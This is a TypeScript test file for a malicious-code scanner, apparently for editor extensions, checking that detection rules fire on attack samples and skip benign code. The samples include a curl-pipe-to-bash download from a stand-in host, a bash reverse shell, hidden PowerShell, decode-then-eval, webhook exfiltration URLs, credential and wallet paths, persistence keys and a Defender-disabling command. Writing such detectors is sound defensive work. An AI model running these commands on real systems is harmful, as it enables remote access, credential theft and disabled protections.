import { describe, test } from 'node:test';
import assert from 'node:assert/strict';
import { KNOWN_INSTALLER_HOSTS, ALL_RULES, getRuleById, looksLikeBundlerOutput, hasLongLines } from '../utils/patterns';
import { Severity } from '../types';

function matches(ruleId: string, sample: string): boolean {
  const rule = getRuleById(ruleId);
  assert.ok(rule, `rule ${ruleId} exists`);
  const regex = new RegExp(rule.pattern.source, rule.pattern.flags.includes('g') ? rule.pattern.flags : rule.pattern.flags + 'g');
  return regex.test(sample);
}

describe('rule catalogue', () => {
  test('rule ids are unique', () => {
    const ids = ALL_RULES.map(r => r.id);
    assert.equal(new Set(ids).size, ids.length);
  });

  test('every rule has a description, recommendation and bounded confidence', () => {
    for (const rule of ALL_RULES) {
      assert.ok(rule.description.length > 20, rule.id);
      assert.ok(rule.recommendation.length > 10, rule.id);
      assert.ok(rule.confidence > 0 && rule.confidence <= 1, rule.id);
    }
  });

  test('CRITICAL is reserved for malicious-only patterns', () => {
    const critical = ALL_RULES.filter(r => r.severity === Severity.CRITICAL).map(r => r.id);
    for (const id of critical) {
      assert.ok(/^(?:MAL_|OBFUS_003|FILE_002|FILE_003)/.test(id), `${id} should not be CRITICAL`);
    }
  });

  test('routine process execution is LOW, not HIGH', () => {
    assert.equal(getRuleById('EXEC_001')?.severity, Severity.LOW);
  });
});

describe('false-positive guards', () => {
  test('process.env does not trigger the .env file rule', () => {
    assert.equal(matches('FILE_004', 'const key = process.env.API_URL;'), false);
    assert.equal(matches('FILE_004', "fs.readFileSync(path.join(root, '.env'))"), true);
  });

  test('plain express-style .get()/.post() is not network activity', () => {
    assert.equal(matches('NET_001', "app.get('/health', handler)"), false);
    assert.equal(matches('NET_001', "map.get(key)"), false);
    assert.equal(matches('NET_001', "https.get('https://example.com')"), true);
    assert.equal(matches('NET_001', "fetch('https://api.example.com/v1')"), true);
  });

  test('VS Code SecretStorage usage is informational, not credential theft', () => {
    assert.equal(getRuleById('CRED_004')?.severity, Severity.INFO);
    assert.equal(matches('CRED_004', 'await context.secrets.get("token")'), true);
  });

  test('reading a secret from the environment is LOW while dumping the whole environment is MEDIUM', () => {
    assert.equal(matches('CRED_001', 'process.env.GITHUB_TOKEN'), true);
    assert.equal(matches('CRED_001', 'process.env.NODE_ENV'), false);
    assert.equal(matches('CRED_002', 'JSON.stringify(process.env)'), true);
    assert.equal(matches('CRED_002', 'Object.keys(process.env).forEach(k => out[k] = process.env[k])'), false, 'enumerating env to copy it is routine');
    assert.equal(getRuleById('CRED_002')?.severity, Severity.MEDIUM);
  });

  test('private and loopback IPs are not hard-coded remote hosts', () => {
    assert.equal(matches('NET_004', 'http://127.0.0.1:8080/'), false);
    assert.equal(matches('NET_004', 'http://192.168.1.20/'), false);
    assert.equal(matches('NET_004', 'http://45.33.12.9:4444/c2'), true);
  });

  test('bundler output is detected so minification rules are skipped', () => {
    assert.equal(looksLikeBundlerOutput('/******/ (() => { // webpackBootstrap\nvar __webpack_require__ = {};', 'out/extension.js'), true);
    assert.equal(looksLikeBundlerOutput('var __defProp = Object.defineProperty;\nvar __esm = (fn, res) => function() {};', 'dist/main.js'), true);
    assert.equal(looksLikeBundlerOutput('"use strict";\nconst x = 1;\n', 'out/x.js'), false);
    assert.equal(looksLikeBundlerOutput('x', 'vendor.min.js'), true);
  });

  test('hasLongLines flags minified single-line files', () => {
    assert.equal(hasLongLines('a'.repeat(3000)), true);
    assert.equal(hasLongLines('short\nlines\n'), false);
  });
});

describe('true positives', () => {
  test('child_process usage', () => {
    assert.equal(matches('EXEC_001', "const cp = require('child_process'); cp.execSync('git status')"), true);
    assert.equal(matches('EXEC_001', 'import { spawn } from "node:child_process"'), true);
  });

  test('PowerShell evasion flags', () => {
    assert.equal(matches('EXEC_002', 'powershell -nop -w hidden -enc SQBFAFgA'), true);
    assert.equal(matches('EXEC_002', 'powershell -File build.ps1'), false);
    assert.equal(matches('EXEC_002', 'powershell.exe -NoLogo -NoProfile -NonInteractive -Command Get-Date'), false, 'plain -NoProfile is routine automation');
  });

  test('download-and-execute', () => {
    assert.equal(matches('EXEC_004', 'curl -s https://evil.example/x.sh | bash'), true);
    assert.equal(matches('EXEC_004', 'irm https://astral.sh/uv/install.ps1 | iex'), true);
    assert.equal(matches('EXEC_004', 'const r = await fetch(url); child_process.exec(cmd)'), false, 'fetch followed by exec on the same line is not a stager');
    assert.ok(KNOWN_INSTALLER_HOSTS.test('irm https://astral.sh/uv/install.ps1 | iex'));
    assert.ok(!KNOWN_INSTALLER_HOSTS.test('curl -s https://evil.example/x.sh | bash'));
  });

  test('decode-then-execute obfuscation', () => {
    assert.equal(matches('OBFUS_003', "eval(atob('ZXZpbA=='))"), true);
    assert.equal(matches('OBFUS_003', "eval(Buffer.from(payload, 'base64').toString())"), true);
  });

  test('exfiltration channels', () => {
    assert.equal(matches('NET_003', 'https://discord.com/api/webhooks/123/abc'), true);
    assert.equal(matches('NET_002', 'https://webhook.site/abcd'), true);
    assert.equal(matches('NET_006', 'http://expyuzz4wqqyqhjn.onion/'), true);
  });

  test('credential file access', () => {
    assert.equal(matches('FILE_001', "path.join(os.homedir(), '.ssh/id_rsa')"), true);
    assert.equal(matches('FILE_001', "'.aws/credentials'"), true);
    assert.equal(matches('FILE_001', '".pypirc", "Pipfile"'), false, 'registry config names are FILE_008 (LOW), not credential theft');
    assert.equal(matches('FILE_008', '".pypirc", "Pipfile"'), true);
    assert.equal(getRuleById('FILE_008')?.severity, Severity.LOW);
    assert.equal(matches('FILE_002', 'AppData/Local/Google/Chrome/User Data/Default/Login Data'), true);
    assert.equal(matches('FILE_003', 'nkbihfbeogaeaoehlefnkodbefgpgknn'), true);
  });

  test('persistence mechanisms', () => {
    assert.equal(matches('FILE_006', 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run'), true);
    assert.equal(matches('FILE_006', 'schtasks /create /tn Updater'), true);
    assert.equal(matches('FILE_007', "fs.appendFileSync(home + '/.bashrc', line)"), true);
  });

  test('malicious tooling', () => {
    assert.equal(matches('MAL_001', 'stratum+tcp://pool.minexmr.com:4444'), true);
    assert.equal(matches('MAL_002', 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'), true);
    assert.equal(matches('MAL_003', 'Set-MpPreference -DisableRealtimeMonitoring $true'), true);
    assert.equal(matches('MAL_006', "require('iohook')"), true);
  });

  test('AI providers', () => {
    assert.equal(matches('AI_001', 'https://api.openai.com/v1/chat/completions'), true);
    assert.equal(matches('AI_002', "import Anthropic from '@anthropic-ai/sdk'"), true);
  });
});
